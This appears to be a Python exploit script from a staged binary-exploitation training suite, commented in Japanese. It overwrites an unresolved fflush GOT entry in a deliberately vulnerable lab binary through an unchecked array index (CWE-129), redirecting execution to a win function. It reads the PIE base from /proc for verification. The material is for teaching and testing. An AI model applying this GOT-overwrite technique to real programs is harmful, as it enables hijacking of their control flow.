"""Lv23: 範囲検査の無い添字（CWE-129）で未解決 GOT を書き換える（x64）。

aarch64 版と同じ題材（`hello_idx.c`）だが、**PIE のベースの扱いが違う**。

- インデックス `i = (GOT + k) - grid` は相対オフセットなので、PIE でもベースで
  打ち消し合う（ここは aarch64 と同じ = ベースを知らなくても届く）
- 値（win の実行時アドレス）はそうはいかない。x86_64 はページが 4KB なので PIE の
  ベースはビット 12-15 が乱数になり、aarch64（64KB ページ）のように「リンク時の
  下位バイトをそのまま書く」手が使えない（実測: qemu のベース 0x555555556000 では
  `0x1070 → 0x11e9` の 2 バイト書き換えが 0x5555555511e9 に飛んで SIGSEGV した）
- そこでここでは**検証ハーネス側**から `/proc/<pid>/maps` でベースを読み、未解決 GOT の
  実際の値を `/proc/<pid>/mem` で見て、違うバイトだけを書く。libc のベースを maps から
  取るのと同じ「qemu/CI 越しの検証用の便宜的な措置」で、本来は書式文字列などで
  リークしてから書く（Lv5 / Lv12 がその手順）

canary はリターンアドレスしか守らず、NX はコード再利用を止めず、PIE は相対書き込みを
止めない。**範囲検査の欠如を止めるのは呼び出し側の検査だけ**。
"""
from .common import *

from x64qemu import read_guest_when

from . import marker as stage_marker

PTR = 8


def run() -> bool:
    from .registry import LEVELS

    name = LEVELS["Lv23"]["binary"]
    elf = ELF(binary(name), checksec=False)
    win, grid, got = elf.sym["win"], elf.sym["grid"], elf.got["fflush"]

    master_fd, slave_fd = pty.openpty()
    set_tty_canonical(slave_fd)   # ^D を EOF として使う
    p = subprocess.Popen(argv(name), stdin=slave_fd, stdout=slave_fd, stderr=slave_fd, close_fds=True, start_new_session=True)
    os.close(slave_fd)            # 親は slave を持たない（持ち続けると子の死が master に届かない）

    base = guest_base(name, p.pid)
    if base is None:
        log.failure("ゲストのベースを maps から取れない")
        reap(p)
        os.close(master_fd)
        return False
    # リロケート済みの値（>= base）が来るまで待つ。read_guest は「安定」しか見ないので、
    # ローダが書く前のリンク時の値（実測 x64: 0x1070）を掴むと偽の FAIL になる。
    raw = read_guest_when(p.pid, base + got, PTR, lambda v: v >= base)
    if raw is None:
        log.failure("未解決 GOT を /proc/<pid>/mem から読めない")
        reap(p)
        os.close(master_fd)
        return False
    orig = int.from_bytes(raw, "little")
    target = base + win
    log.info(f"base={base:#x} win={target:#x} fflush@got(未解決)={orig:#x} grid={grid:#x}")
    if orig == 0 or orig < base:
        log.failure("未解決 GOT の値が想定外（すでに解決済み？ -z lazy でビルドした？）")
        reap(p)
        os.close(master_fd)
        return False

    wrote = []
    for k in range(PTR):
        if (orig >> (8 * k)) & 0xFF == (target >> (8 * k)) & 0xFF:
            continue
        idx, val = got + k - grid, (target >> (8 * k)) & 0xFF
        os.write(master_fd, f"{idx}\n{val}\n".encode())
        wrote.append(f"byte{k}={val:#04x}@grid[{idx}]")
        time.sleep(0.05)
    log.info("書き換えたのは下位 " + ", ".join(wrote))

    time.sleep(0.1)
    os.write(master_fd, b"\x04")  # EOF → ループ脱出 → fflush(stdout) → win()
    # 出力を読みながら終了を待つ。pty 越しの qemu は終了の観測が数秒ずれることがある
    # （実測: 同じ手順で poll() が 0 を返す回と None のままの回が混ざった）ので、
    # 判定は台帳のマーカーで行い、終了コードはログに残すだけにする。
    chunks = []
    for _ in range(25):
        chunks.append(read_for(master_fd, 0.2))
        if p.poll() is not None:
            break
    rc = p.poll()
    chunks.append(read_for(master_fd, 0.2))
    out = b"".join(chunks).decode(errors="replace")
    reap(p)
    os.close(master_fd)
    print(out[-OUT_TAIL:])
    log.info(f"exit status = {rc}")
    return stage_marker(23) in out
